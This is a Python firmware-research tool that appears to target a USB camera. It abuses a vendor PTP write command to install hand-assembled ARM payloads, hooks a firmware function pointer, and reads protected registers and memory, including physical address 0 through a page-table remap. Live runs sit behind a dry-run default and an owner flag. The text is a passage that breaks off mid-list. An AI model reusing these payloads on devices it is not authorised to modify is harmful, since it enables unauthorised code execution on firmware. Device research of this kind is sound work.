#!/usr/bin/env python3
"""sidc-payload.py — T-236 Phase B payload-round tool (OWNER-GATED; dry-run default).

This tool is the A8 deliverable of T-236: it writes a host-supplied A32 shim into
the F79 window through the validated 0x1027 Write arm, verifies it by read-back,
installs firmware-resident cache-maintenance gadgets through the +0x890 FreeNode
hook, installs the shim itself, and restores the installed hook.  Every stage is
printed by --plan; --run is refused unless BOTH --run and --i-understand-this-is-
owner-gated are supplied, and Phase B is NOT authorised by the static task.

Hard boundaries (the tool enforces them):
  * op 0x1027 only for window access (Send = read, Write = write);
  * op 0x1002 / 0x1014 for the PTP session only;
  * NO 0x1025 and NO 0x1021..0x1026 anywhere (no trigger op, no COLDDATA save);
  * window writes only at offsets >= 0x400 (nothing in the COLDDATA record);
  * the original +0x890 family is always restored and verified after every hook
    write, before the card may be reseated;
  * never use 0x4000114C (it clears SCTLR cache-enable bits).

Reseat resilience (T-240): the camera drops and re-raises its USB connection on
card-in, so --run opens the device at startup and reopens it after every owner
pause, and reopens reactively if a command hits a stale handle (USBError 19).
The PTP command sequence, the restore-first abort discipline and the owner gate
are unchanged; only the transport/recovery layer moves.  Evidence:
research/tooling/T-240-reseat-resilience.md (tests/t240-reseat-resilience.py).

Merged-gadget variant (T-241, SELECTABLE, NOT the default): --merged replaces
the two flash-resident cache gadgets (0x40002618 DCCISW, then 0x40002720
ICIALLU) with the single merged routine 0x40002740, which does DCCSW (clean L1 D
by set/way) + ICIALLU in one invocation.  That turns the three-pop round into
two pops and removes the reseat between them.  0x40002740 is UNREFERENCED
resident code: 0 indexed callers, 0 raw B/BL/BLX(imm) targeting it, no literal
word, no dispatcher-table entry (T-241 re-derivation; T-236 4.3; T-238 claim 4).
Invoking it would be its first-ever call - the variant's distinct qualitative
risk, stated in research/disassembly/T-241-merged-gadget-round.md.  The default
plan and its CLI output are untouched; the owner gate is unchanged.

Post-pop image check (T-244, Failure F66): the shim increments the counter word
at A+0x1C by design, so the checks taken AFTER the payload pop compare the five
instruction words and two literal words only; the counter's value and delta are
logged as the round's headline result.  Checks taken before the payload pop keep
the full 32-byte comparison, so a counter that moves early is still caught.
Every hook-family restore, in-flow and abort-path, logs its verification outcome.

Read-out variant (T-245, SELECTABLE, NOT the default): --readout replaces the
32-byte shim with the 280-byte read-out payload (63 instructions + 7 literals,
18 x 16-B install blocks at window offset 0x9FE) plus its 8 x 44-B slot region
and 14-word trailer at 0xBFE (26 x 16-B pre-state blocks).  The round is the
merged recipe: P0 baseline (family, heads, placement AND output-region stability
double-reads, COLDDATA tail) -> P1 the 18 code + 26 output block writes and their
read-back verification -> P2 the merged pop under 0x40002740 (the free must
happen; the counter/MAGIC/slots must NOT move) -> P3 the payload pop under
0x40E4E900 and the read-back sweep -> P4 final reads.  The payload's counter is
seed+n even beyond the cap; the index saturates at 8.  The sweep verifies the
counter/index/LAST triple, MAGIC 0x52454144 ("READ"), the free-head ring
(slot[i].free_head = i==0 ? F0 : slot[i-1].node), the slot/record agreement and
the pre-pop head baseline, and it classifies PASS / INCONCLUSIVE / ANOMALY per
T-245 section 8.  The image is hash-pinned; the tool installs those exact bytes
and never re-encodes them.

Memory-read variant (T-249, SELECTABLE, NOT the default): --memread installs a
584-byte payload whose host-written request block selects one of three read
modes: 0 = CPSR + MIDR/MPIDR/CTR/CLIDR/SCTLR/ACTLR/TTBR0/TTBR1/TTBCR/DACR/
PRRR/NMRR/VBAR/CONTEXTIDR; 1 = a contiguous L1 entry dump from a host-supplied
table VA (<= 64 entries); 2 = a bounded word copy from a host-supplied VA
(<= 0x380 B).  Only the first invocation does the request (counter-guarded);
every invocation increments the counter and tail-branches to the installed
hook.  The payload validates the request magic and checksum BEFORE any read and
reports RES_STATE 0xE0/0xE1 on a bad request/args.  The output region starts at
0x40E4ED00, 0x18 B above the VFS+0x3E6 sentinel that FUN_4005c3b4 returns (a
literal target the earlier extent did not reach).  --stage selects the mode;
--l1-start/--l1-count and --src/--len parameterise modes 1 and 2.  The image is
hash-pinned; the round is the same merged pop + payload pop + capture shape.

T-245 section 8 check 7 says "T.F0/T.U0 equal the host's pre-pop baseline heads
(0x121A read at P0)".  That reference point cannot hold in a two-pop round: the
merged pop already pushed nodes, so the payload's F0/U0 are the P3 pre-payload
heads.  This tool compares against the P3 pre-payload read and logs it; see
research/tooling/T-246-readout-encoding.md.

Evidence and design (all static, at repo HEAD ec7d701):
  research/disassembly/T-236-payload-round.md
  research/disassembly/T-234-freenode-hook-target.md
  research/disassembly/T-216-0x1027-window-map.md
  research/disassembly/T-221-payload-acceptance.md
  research/hardware/t226-ddi0406c-tre-semantics.md

Usage (dry-run; no USB access):
  python3 -I tools/h12/sidc-payload.py --plan
  python3 -I tools/h12/sidc-payload.py --check-image

Owner-gated live use (NOT part of T-236):
  python3 -I tools/h12/sidc-payload.py --run --i-understand-this-is-owner-gated
  python3 -I tools/h12/sidc-payload.py --restore --i-understand-this-is-owner-gated
"""
from __future__ import annotations

import argparse
import hashlib
import importlib.util
import os
import signal
import struct
import sys
import time

# --- validated constants (T-214/T-215/T-216/T-221/T-234/T-236) --------------

VID, PID = 0x04CB, 0x030A
REC_BASE = 0x40E4DF02           # F79 write window base
OP_RDWR = 0x1027                # P1 = (mode<<16)|offset ; mode 0 = Send, 1 = Write
OP_OPEN = 0x1002
OP_CLOSE = 0x1014
WINDOW_OFF_MAX = 0xFFFF
RECORD_HI = 0x400               # COLDDATA record: never write below this offset

HOOK_OFF = 0x122A               # 16-byte block; dword 1 = [VFS+0x890]
FAMILY = [0x4005B8E4, 0x4005B90C, 0x4005B72C, 0x40E62C58]  # installed block

#: Placement chosen by T-236: window offset 0x9FE, VA 0x40E4E900.
#: 0x40E4E900 mod 4 == 0 (A32 entry); 0x9FE mod 4 == 2; the whole 32-byte
#: image and the counter live in the 64-byte D line [0x900,0x940).
PLACE_OFF = 0x9FE
PLACE_VA = REC_BASE + PLACE_OFF          # 0x40E4E900
COUNTER_VA = PLACE_VA + 0x1C             # 0x40E4E91C
COUNTER_SEED = 0x5A5A0000
TAIL_TARGET = 0x4005B90C                 # the installed FreeNode hook (returns 1)

#: The five A32 instructions and the three literal words (T-236 A6).
PAYLOAD_WORDS = [
    0xE59F200C,   # ldr r2, [pc, #12]   ; r2 = &COUNTER (literal at +0x14)
    0xE5923000,   # ldr r3, [r2]
    0xE2833001,   # add r3, r3, #1
    0xE5823000,   # str r3, [r2]
    0xE59FF000,   # ldr pc, [pc, #0]    ; tail-branch to TAIL_TARGET (literal at +0x18)
    COUNTER_VA,   # +0x14 literal: address of COUNTER
    TAIL_TARGET,  # +0x18 literal: 0x4005B90C (bit 0 = 0 -> A32)
    COUNTER_SEED, # +0x1C COUNTER
]
PAYLOAD = b"".join(struct.pack("<I", w) for w in PAYLOAD_WORDS)
PAYLOAD_POOL_WORDS = 3                  # the 5 instructions + 3 literals (T-313 C-4)
PAYLOAD_SHA256 = "8cb2372700b74ff8806fa133e9605d4bce38b5b04ade1273e73362db12697dd7"

#: Index of the counter word inside PAYLOAD_WORDS: the word at A+0x1C.  The
#: shim increments it on every invocation by design, so a post-pop comparison
#: that includes it can never pass a successful round (Failure F66).
PAYLOAD_COUNTER_INDEX = 0x1C // 4     # == len(PAYLOAD_WORDS) - 1


def payload_image_ok(got: list[int] | None, exempt_counter: bool = False) -> bool:
    """True if a read-back placement image equals the A6 payload.

    ``exempt_counter`` drops the counter word at A+0x1C from the comparison.
    The payload itself increments that word, so the checks taken AFTER the
    payload pop use the exemption; every earlier check keeps the full 32-byte
    comparison and still catches a counter that moved before the payload ran.
    """
    if got is None:
        return False
    n = PAYLOAD_COUNTER_INDEX if exempt_counter else len(PAYLOAD_WORDS)
    return got[:n] == PAYLOAD_WORDS[:n]


def result_line(counter: int | None) -> str:
    """The round's headline: the counter value and its delta from the seed."""
    if counter is None:
        return "ROUND RESULT: counter unreadable - n is UNKNOWN"
    delta = (counter - COUNTER_SEED) & 0xFFFFFFFF
    return (f"ROUND RESULT: counter {counter:#010x} - delta +{delta} from the "
            f"seed {COUNTER_SEED:#010x}")


#: The two flash-resident gadgets the report grades (A2/A4).  The merged
#: 0x40002740 variant is documented but not the default (see A8 in the report).
GADGET_D = 0x40002618   # DCCISW (clean+invalidate L1 D by set/way), returns 0x2000
GADGET_I = 0x40002720   # ICIALLU + DSB + ISB, leaves r0 = rec (>= 0)

#: T-241 merged variant: one call does DCCSW (clean L1 D by set/way) + ICIALLU.
#: mov r3,lr; bl 0x40002660; mov lr,r3; b 0x40002720.  Returns r0 = 0x2000
#: (positive, not 1), clobbers r0/r3/flags, restores lr, uses no stack.
#: UNREFERENCED resident code: 0 indexed callers, 0 raw B/BL/BLX(imm), no
#: literal word and no dispatcher-table entry reach it.  Selecting --merged
#: would be its first-ever invocation.
MERGED_GADGET = 0x40002740

# --- T-245 read-out variant (SELECTABLE, NOT the default) -------------------
# The 280-byte read-out payload: 63 instructions + 7 literals, 18 x 16-B install
# blocks at the T-236 placement, and the 8 x 44-B slot region + 14-word trailer
# it writes at every k=0 free.  The image is the T-245 dual-encoded image,
# hash-pinned; this tool installs those exact bytes and never re-encodes them.
RO_A_OFF = PLACE_OFF                     # 0x09FE (the T-236 placement)
RO_A_VA = PLACE_VA                       # 0x40E4E900
RO_CODE_LEN = 0x118                      # 70 words
RO_POOL_WORDS = 7                        # the 63 instructions + 7 literals (T-313 C-4)
RO_INSTALL_LEN = 0x120                   # 18 x 16 B; 8 B zero pad after the image
RO_CODE_BLOCKS = RO_INSTALL_LEN // 16    # 18
RO_IMAGE_SHA256 = "66e37acf45f10e2806c3623204b3c139868c5b92e7ec78a61266553c655acc43"

#: 70 words = 63 instructions + 7 literals, in VA order from 0x40E4E900 (the
#: per-row offset is the install block's window offset).  The tool verifies this
#: list against RO_IMAGE_SHA256 before any use; the trailing two words of the
#: 18th install block are zero padding, added by readout_install_blocks().
RO_IMAGE_WORDS = [
    # 0x09FE
    0xE59F20F8, 0xE5923000, 0xE2833001, 0xE5823000,   # ctr++; ldr/lsl
    # 0x0A0E
    0xE59F20F0, 0xE5821000, 0xE59F20E4, 0xE5923000,   # LAST=node; idx
    # 0x0A1E
    0xE3530008, 0x2A000032, 0xE283C001, 0xE582C000,   # cmp #8; bhs tail
    # 0x0A2E
    0xE083C183, 0xE08CC083, 0xE1A0C10C, 0xE59F30C8,   # 44*idx; &OUT
    # 0x0A3E
    0xE083C00C, 0xE15C0003, 0x1A000013, 0xE59F30BC,   # dst; bne snap; VFS
    # 0x0A4E
    0xE593287C, 0xE58C2160, 0xE5932880, 0xE58C2164,   # trailer F0/U0
    # 0x0A5E
    0xE5932884, 0xE58C2168, 0xE5932888, 0xE58C216C,   # stride/capacity
    # 0x0A6E
    0xE58C0170, 0xE59022A0, 0xE58C2174, 0xE59022B0,   # rec; root; cwd
    # 0x0A7E
    0xE58C2178, 0xE590229C, 0xE58C217C, 0xE5902038,   # disc; desc
    # 0x0A8E
    0xE58C2180, 0xE59F2078, 0xE58C2184, 0xE58C1000,   # MAGIC; slot node
    # 0x0A9E
    0xE5913000, 0xE58C3004, 0xE5913004, 0xE58C3008,   # node fields
    # 0x0AAE
    0xE5913008, 0xE58C300C, 0xE591300C, 0xE58C3010,
    # 0x0ABE
    0xE5913020, 0xE58C3014, 0xE5913024, 0xE58C3018,
    # 0x0ACE
    0xE5913038, 0xE58C301C, 0xE591306C, 0xE58C3020,
    # 0x0ADE
    0xE5913070, 0xE58C3024, 0xE59F3020, 0xE593387C,   # flags; free head
    # 0x0AEE
    0xE58C3028, 0xE59FF000, 0xE320F000, 0x4005B90C,   # tail-branch
    # 0x0AFE (literals)
    0x40E4EC88, 0x40E4EC8C, 0x40E4EC90, 0x40E4EB00,
    # 0x0B0E (literals)
    0x40E4E8A0, 0x52454144,
]

#: The output region: 8 slots of 11 words (44 B) + a 14-word trailer, 64-B
#: aligned, 0x1A0 B = 26 x 16-B blocks.  All offsets are window-relative.
RO_OUT_OFF = 0x0BFE                      # VA 0x40E4EB00
RO_OUT_VA = REC_BASE + RO_OUT_OFF
RO_OUT_LEN = 0x1A0
RO_OUT_BLOCKS = RO_OUT_LEN // 16         # 26
RO_CAP = 8                               # slot cap; INDEX saturates here
RO_SLOT_WORDS = 11                       # 44 B per slot
RO_TRAILER_OFF = 0x0D5E                  # VA 0x40E4EC60
RO_TRAILER_WORD = (RO_TRAILER_OFF - RO_OUT_OFF) // 4     # 88
RO_MAGIC = 0x52454144                    # "READ"
RO_SEED = COUNTER_SEED                   # 0x5A5A0000
RO_STATE_OFF = 0x0D86                    # [counter, index, last, pad]
RO_INDEX_OFF = 0x0D8A
RO_LAST_OFF = 0x0D8E
RO_PAD_OFF = 0x0D92
RO_COUNTER_WORD = (RO_STATE_OFF - RO_OUT_OFF) // 4       # 98
RO_HEADS_OFF = 0x121A                    # VFS+0x87C (free) / +0x880 (in-use)
RO_TAIL_OFF = 0x3F0                      # COLDDATA tail block (byte-14 health)

#: Read-out round abort/result codes (distinct from the other variants and from
#: EXIT_LINK_LOST/EXIT_CLEANUP_FAILED).  The suite asserts these by name.
RC_RO_BASELINE_HOOK = 80
RC_RO_BASELINE_HEADS = 81
RC_RO_STABILITY = 82
RC_RO_CODE_WRITE = 83
RC_RO_OUT_WRITE = 84
RC_RO_READBACK = 85
RC_RO_MERGED_INSTALL = 86
RC_RO_MERGED_NO_FREE = 87
RC_RO_MERGED_COUNTER = 88
RC_RO_MERGED_OUTPUT = 89
RC_RO_MERGED_RESTORE = 90
RC_RO_MERGED_POST_MOUNT = 91
RC_RO_PAYLOAD_INSTALL = 92
RC_RO_PAYLOAD_NO_FREE = 93
RC_RO_PAYLOAD_CODE = 94
RC_RO_PAYLOAD_RESTORE = 95
RC_RO_PAYLOAD_POST_MOUNT = 96
RC_RO_FINAL = 97
RC_RO_RESTORE_FAILED = 98
RC_RO_INCONCLUSIVE = 100
RC_RO_ANOMALY = 101

# --- T-249 memory-read variant (SELECTABLE, NOT the default) -----------------
# One 584-byte A32 payload at the T-236 placement.  A host-written request block
# selects: mode 0 = CPSR + the 14 CP15 registers; mode 1 = L1 entry dump from a
# host-supplied table VA; mode 2 = a bounded word copy from a host-supplied VA.
# Only the FIRST invocation does the request (counter-guarded); every invocation
# increments the counter and tail-branches to the installed hook 0x4005B90C.
MR_A_OFF = PLACE_OFF                     # 0x09FE
MR_A_VA = PLACE_VA                       # 0x40E4E900
MR_CODE_SPAN = 0x1B0                     # 27 x 16-B install blocks; ends 0x40E4EAB0
MR_CODE_BLOCKS = MR_CODE_SPAN // 16      # 27
# T-294: the install footprint is PER-SELECTION. Every proven image keeps this
# default byte-identically; use_m4i_image alone installs a longer span (the
# MR4I constants below) whose end 0x40E4F0D0 stays inside the censused gap
# 0x1216 and clear of the 0x123A/0x124A grains. All operational sites use
# MR_IMAGE_SPAN / MR_IMAGE_BLOCKS (the current selection's footprint).
MR_IMAGE_SPAN = MR_CODE_SPAN
MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
MR_IMAGE_LEN = 372                       # 93 words
MR_IMAGE_SHA256 = "10ef71212811c79a32320b8435643c612191128da45f89bd54c07727b1899542"
MR_OUT_OFF = 0x0BFE                      # VA 0x40E4EB00 (the T-245 live-proven output)
MR_OUT_VA = REC_BASE + MR_OUT_OFF
MR_OUT_LEN = 0x1A0                       # 26 x 16-B blocks; ends 0x40E4ECA0
MR_OUT_BLOCKS = MR_OUT_LEN // 16         # 26
MR_DATA_OFF = 0x40
MR_CHUNK = 0x140                         # mode-2 bytes/round if modes 1/2 are re-added
MR_MAX_ENTRIES = 0                       # this image implements mode 0 only
MR_SEED = COUNTER_SEED                   # 0x5A5A0000
MR_REQ_MAGIC = 0x52455100                # "REQ\0"
MR_RES_MAGIC = 0x52454144                # "READ"
MR_SALT = 0x5A5A5A5A
MR_REQ_MAGIC_OFF = 0x00
MR_REQ_MODE_OFF = 0x04
MR_REQ_ARG0_OFF = 0x08
MR_REQ_ARG1_OFF = 0x0C
MR_REQ_ARG2_OFF = 0x10
MR_REQ_CHECK_OFF = 0x14
MR_SAVE_R0_OFF = 0x18
MR_SAVE_R1_OFF = 0x1C
MR_COUNTER_OFF = 0x20
MR_RES_STATE_OFF = 0x24
MR_RES_COUNT_OFF = 0x28
MR_RES_SUM_OFF = 0x2C
MR_RES_MAGIC_OFF = 0x30
MR_RES_ARG0_OFF = 0x34
MR_RES_ARG1_OFF = 0x38
MR_STATE_OFF = MR_OUT_OFF + MR_SAVE_R0_OFF      # 0xC16: save_r0/save_r1/counter/state
MR_RESULT_OFF = MR_OUT_OFF + MR_RES_COUNT_OFF   # 0xC26: count/sum/magic/arg0
MR_RESULT2_OFF = MR_OUT_OFF + MR_RES_ARG1_OFF   # 0xC36: arg1/flags/data0/data1
MR_SENTINEL_OFF = 0x0DE6                 # VFS+0x448: the FUN_4005c3b4 literal target
MR_RES_DONE = 1
MR_RES_BAD_REQ = 0xE0
MR_RES_BAD_ARGS = 0xE1

MR_LAYOUT = "A"                      # informational only; no output is added
MR_B_A_OFF = 0x100E                  # VA 0x40E4EF10 = object 1 + 0x228
MR_B_A_VA = REC_BASE + MR_B_A_OFF


def use_memread_layout_b() -> None:
    """T-255 layout B: install the same image outside both name buffers."""
    global MR_A_OFF, MR_A_VA
    MR_A_OFF, MR_A_VA = MR_B_A_OFF, MR_B_A_VA

# --- T-261 mode-2 bounded-read variant (SELECTABLE, NOT the default) ---------
# One 424-byte A32 payload at the T-255 layout-B placement.  A host-written
# request block selects mode 2 only: src must lie in the F88-measured 64-KB
# Normal WB large page at 0x3F000000, len is bounded by the 352-B data area, and
# the payload reads L2[0] (at VA 0x3F006400) and requires the 64-KB large-page
# descriptor 0x3F005415 before the first target read.  MR_POOL_WORDS lets
# _check_image_memread skip the whole literal pool (6 / 8 / 10); every other
# m2-specific check is gated on M2READ, so the existing outputs are byte-identical.
M2READ = False
MR2_SRC = 0x3f000b34          # the first target (F72 re-point; F88 measured)
MR2_LEN = 0x160                 # the first round's byte length
MR2_MAXLEN = 0x160              # the data-area capacity (OUT_LEN - DATA_OFF)
MR2_PAGE = 0x3f000000          # the measured Normal WB large page
MR2_PAGE_LEN = 0x10000            # 64 KB
MR2_L2_VA = 0x3f006400        # the coarse L2; word 0 == L2[0]
MR2_DESC = 0x3f005415          # the reachable builder's fill value
MR2_IMAGE_WORDS = [
    0xE59FC178, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2164, 0xE1530002, 0x1A000051, 0xE59C3000, 0xE59F2158, 0xE1530002,
    0x1A000044, 0xE59C0004, 0xE3500002, 0x1A000041, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833001, 0xE0833002, 0xE0833000, 0xE59F012C, 0xE0833000,
    0xE59C0014, 0xE1530000, 0x1A000036, 0xE3110003, 0x1A000036, 0xE3120003,
    0x1A000034, 0xE3520E16, 0x8A000032, 0xE59F0104, 0xE0413000, 0xE3530801,
    0x2A00002E, 0xE0833002, 0xE3530801, 0x8A00002B, 0xEE123F10, 0xE59F00E8,
    0xE0033000, 0xE59F00E4, 0xE1530000, 0x1A000027, 0xEE123F50, 0xE3530021,
    0x1A000024, 0xE2803B09, 0xE5930000, 0xE58C003C, 0xE59F30C4, 0xE0003003,
    0xE59F00C0, 0xE1530000, 0x1A00001E, 0xE0813002, 0xE28C0040, 0xE3A0C000,
    0xE1510003, 0x2A000003, 0xE4912004, 0xE4802004, 0xE08CC002, 0xEAFFFFF9,
    0xE1A0200C, 0xE59FC06C, 0xE58C202C, 0xE040300C, 0xE2433040, 0xE1A03123,
    0xE58C3028, 0xE59C1008, 0xE58C1034, 0xE59C200C, 0xE58C2038, 0xE59F2068,
    0xE58C2030, 0xE3A02001, 0xE58C2024, 0xEA000008, 0xE3A020E0, 0xEA000004,
    0xE3A020E1, 0xEA000002, 0xE3A020E2, 0xEA000000, 0xE3A020E3, 0xE58C2024,
    0xEAFFFFFF, 0xE59C0018, 0xE59C101C, 0xE59FF000, 0xE320F000, 0x4005B90C,
    0x40E4EB00, 0x5A5A0001, 0x52455100, 0x5A5A5A5A, 0x3F000000, 0xFFFFE000,
    0x3F004000, 0xFFFF0033, 0x3F000011, 0x52454144,
]
MR2_IMAGE_LEN = 424
MR2_IMAGE_SHA256 = "f394cb077d5d08e0d3fdab74af2a08c8952175c4a5b98369fa2374823682a2c8"


def use_m2_image() -> None:
    """T-261: install the mode-2 bounded-read image and its request constants."""
    global M2READ, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M2WREAD, M4READ, M4CREAD, M4IREAD
    M2READ = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M2WREAD = False   # the selectors are mutually exclusive (the T-288 relaunch fix)
    M4READ = M4CREAD = M4IREAD = False   # the full exclusivity (the T-294 driver switches mid-process)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR2_IMAGE_WORDS)
    MR_IMAGE_LEN = MR2_IMAGE_LEN
    MR_IMAGE_SHA256 = MR2_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 10


# --- T-289 mode-4 C' one-shot PA-0 read (SELECTABLE, NOT the default) ---------
# One 424-byte A32 payload at the T-255 layout-B placement - exactly the T-261
# footprint (106 words, 27 x 16-B install blocks, 8 B margin).  Mode 4 takes NO
# host address: the request is (mode=4, arg0=0, arg1=0x160) and the image masks
# IRQ+FIQ, re-checks the measured MMU state (TTBR0 0x3F00404A whole-word, TTBCR
# 0x21, DACR 1) and the dormant PA-0 L2 (16 x 0x00005615, F101), records L1[0]
# at +0x34 and refuses unless it is 0, maps L1[0] = 0x3F006001 (the reset
# builder's own word) with STR -> DCCMVAU(PoU) -> DSB -> TLBIMVA(0) -> DSB -> ISB,
# copies [0, 0x160) of PA 0 into the data area with a checksum, restores L1[0]=0
# with the same maintenance and verifies the read-back at +0x3C, restores the
# CPSR and tail-calls.  The counter guard sits BEFORE cpsid: the deterministic
# n=2 second invocation is a no-op that touches no CP15 register and no table
# word.  Refusal codes 0xE0/0xE2/0xE3/0xE4/0xE5, all before any table write.
# Design + offline verification: research/disassembly/T-289-cprime-design.md;
# scripts/disassembly/t289_cprime_image.py re-assembles this exact word list
# with clang (byte-for-byte) and proves the semantics with an interpreter.
M4READ = False
MR4_ARG0 = 0                      # the fixed source: VA 0 (no host address)
MR4_ARG1 = 0x160                  # the fixed first-round read: the vectors
MR4_COUNT = 88                    # MR4_ARG1 // 4 words per round
MR4_IMAGE_WORDS = [
    0xE59FC184, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2170, 0xE1530002, 0x1A000054, 0xE10F2000, 0xE58C2038, 0xF10C00C0,
    0xE59C0004, 0xE59C1008, 0xE59C200C, 0xE3500004, 0x13A020E0, 0x1A000048,
    0xE3510000, 0x13A020E0, 0x1A000045, 0xE3520E16, 0x13A020E0, 0x1A000042,
    0xEE122F10, 0xE59F3128, 0xE1520003, 0x13A020E2, 0x1A00003D, 0xEE122F50,
    0xE3520021, 0x13A020E2, 0x1A000039, 0xEE132F10, 0xE3520001, 0x13A020E2,
    0x1A000035, 0xE59F1108, 0xE3052615, 0xE3A00010, 0xE4913004, 0xE1530002,
    0x13A020E4, 0x1A00002E, 0xE2500001, 0x1AFFFFF9, 0xE59F30D8, 0xE5932000,
    0xE58C2034, 0xE3520000, 0x13A020E3, 0x1A000026, 0xE59F20C4, 0xE5832000,
    0xEE073F3B, 0xF57FF04F, 0xE3A00000, 0xEE080F37, 0xF57FF04F, 0xF57FF06F,
    0xE28C0040, 0xE3A01000, 0xE3A0C000, 0xE3510E16, 0x2A000003, 0xE4912004,
    0xE4802004, 0xE08CC002, 0xEAFFFFF9, 0xE1A0200C, 0xE59FC06C, 0xE58C202C,
    0xE3A00058, 0xE58C0028, 0xE59F2070, 0xE58C2030, 0xE3A02001, 0xE58C2024,
    0xE3A02000, 0xE5832000, 0xEE073F3B, 0xF57FF04F, 0xE3A00000, 0xEE080F37,
    0xF57FF04F, 0xF57FF06F, 0xE5932000, 0xE58C203C, 0xE3520000, 0x13A020E5,
    0x0A000000, 0xE58C2024, 0xE59C2038, 0xE121F002, 0xE59C0018, 0xE59C101C,
    0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00, 0x5A5A0001, 0x3F00404A,
    0x3F004000, 0x3F006001, 0x52454144, 0x3F006000,]
MR4_IMAGE_LEN = 424
MR4_IMAGE_SHA256 = "2f583e99103733c1209724c1e63aad33eebd15e171f63e6aef7d003c0c3e3337"


def use_m4_image() -> None:
    """T-289: install the mode-4 C' one-shot PA-0 read image."""
    global M4READ, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M4CREAD, M2READ, M2WREAD, M4IREAD
    M4READ = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M4CREAD = False   # the selectors are mutually exclusive (the T-288 relaunch fix)
    M2READ = M2WREAD = M4IREAD = False   # the full exclusivity (the T-294 driver switches mid-process)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR4_IMAGE_WORDS)
    MR_IMAGE_LEN = MR4_IMAGE_LEN
    MR_IMAGE_SHA256 = MR4_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 7


# --- T-288 mode-2 whitelist variant (SELECTABLE, NOT the default) -------------
# The mode-2 image with words 33..56 (the window-page range check + the
# TTBR0/TTBCR/L2[0] pre-checks) replaced by the whitelist loop and its 4-entry
# table: the loader's own record, exactly the owner's four ranges (the gate
# outputs AD0..ADC, the ADC snapshot word, the 0x200-B staged-window snapshot,
# the 0x24-B second snapshot) - all inside the identity-mapped L1[0x400]
# Normal PL1 RW section (the T-272 map).
#
# 2026-12-02 (the external review of commits 668ba2b/76138fe): the committed
# w45 was E59CC038 (ldr ip,[ip,#0x38]) - the count loaded into the
# request-block base - so an entry>1 pass computed the copy destination from
# the destroyed ip (VA 0x44) and the first str took the data abort: three live
# camera crashes.  The rewrite fixes BOTH review findings: (1) w45 is
# E59C3038 (ldr r3,[ip,#0x38] - ip invariant across the loop); (2) w47 is a
# NEW store-back (str r3,[ip,#0x38]) so the count slot actually decrements -
# the old loop reloaded 4 every iteration and NEVER terminated on a
# non-matching request (the refusal path was unreachable; the S4 emulation
# gate caught this second defect during the fix).
# The +1 word shifts the table/tail/pool: 107 words / 428 B (the m4c
# precedent placement, 27 x 16-B install blocks); the five head literal
# offsets (w0/w6/w10/w22/w33) each +4; w44's pass branch -> w58; the pool's
# table literal -> 0x40E4EFD8.  The tail w58..w95 is byte-identical to the
# mode-2 image's w57..w94; every internal branch/literal offset inside the
# shifted region is unchanged (both ends moved together).  The other images
# (mode-0/1/2/4/m4c, the k1-tail base) are untouched.
# Driver-selected only (use_m2w_image); no CLI flag.  REQUIRED before any
# live arm: tests/t288-emulation.py (the S4 instruction-level gate) - it
# executes this image for every session request + a non-matching request and
# negative-controls the committed defect class.
# Pre-declaration: research/disassembly/T-288-predecl.json (the static bytes
# are all zeros; the decision table is fully pre-determined).
M2WREAD = False
MR2W_RANGES = ((0x40000AD0, 0x40000AE0), (0x40000C40, 0x40000C44),
               (0x40000C80, 0x40000E80), (0x40000E80, 0x40000EA4))
MR2W_IMAGE_WORDS = [
    0xE59FC17C, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2168, 0xE1530002, 0x1A000051, 0xE59C3000, 0xE59F215C, 0xE1530002,
    0x1A000044, 0xE59C0004, 0xE3500002, 0x1A000041, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833001, 0xE0833002, 0xE0833000, 0xE59F0130, 0xE0833000,
    0xE59C0014, 0xE1530000, 0x1A000036, 0xE3110003, 0x1A000036, 0xE3120003,
    0x1A000034, 0xE3520E16, 0x8A000032, 0xE59F0108, 0xE0813002, 0xE58C303C,
    0xE3A03004, 0xE58C3038, 0xE4903004, 0xE1510003, 0xE4903004, 0x3A000002,
    0xE0623003, 0xE1530001, 0x2A00000C, 0xE59C3038, 0xE2533001, 0xE58C3038,   # w45 FIXED (was E59CC038 = ldr ip); w47 NEW: the count store-back (the review's S5)
    0x1AFFFFF4, 0xEA000022, 0x40000AD0, 0x40000AE0, 0x40000C40, 0x40000C44,
    0x40000C80, 0x40000E80, 0x40000E80, 0x40000EA4, 0xE0813002, 0xE28C0040,
    0xE3A0C000, 0xE1510003, 0x2A000003, 0xE4912004, 0xE4802004, 0xE08CC002,
    0xEAFFFFF9, 0xE1A0200C, 0xE59FC06C, 0xE58C202C, 0xE040300C, 0xE2433040,
    0xE1A03123, 0xE58C3028, 0xE59C1008, 0xE58C1034, 0xE59C200C, 0xE58C2038,
    0xE59F2068, 0xE58C2030, 0xE3A02001, 0xE58C2024, 0xEA000008, 0xE3A020E0,
    0xEA000004, 0xE3A020E1, 0xEA000002, 0xE3A020E2, 0xEA000000, 0xE3A020E3,
    0xE58C2024, 0xEAFFFFFF, 0xE59C0018, 0xE59C101C, 0xE59FF000, 0xE320F000,
    0x4005B90C, 0x40E4EB00, 0x5A5A0001, 0x52455100, 0x5A5A5A5A, 0x40E4EFD8,
